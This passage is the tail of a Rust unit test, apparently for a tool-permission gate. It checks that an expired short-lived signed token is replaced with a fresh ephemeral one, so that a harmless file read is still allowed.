        let short = ephemeral_signed_scope_with_ttl(1).expect("short-lived ephemeral token");
        let short_id = short.token_id().to_string();
        gate.replace_signed_scope_for_test(short);
        std::thread::sleep(std::time::Duration::from_millis(1200));
        let outcome = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(
            !outcome.blocked,
            "expired ephemeral token must be refreshed so the session can continue: {:?}",
            outcome.decision.reasons
        );
        let refreshed = gate.signed_scope().expect("signed scope after refresh");
        assert_ne!(
            refreshed.token_id(),
            short_id,
            "refresh must mint a new ephemeral token"
        );
        assert!(refreshed.is_ephemeral());
    }
}
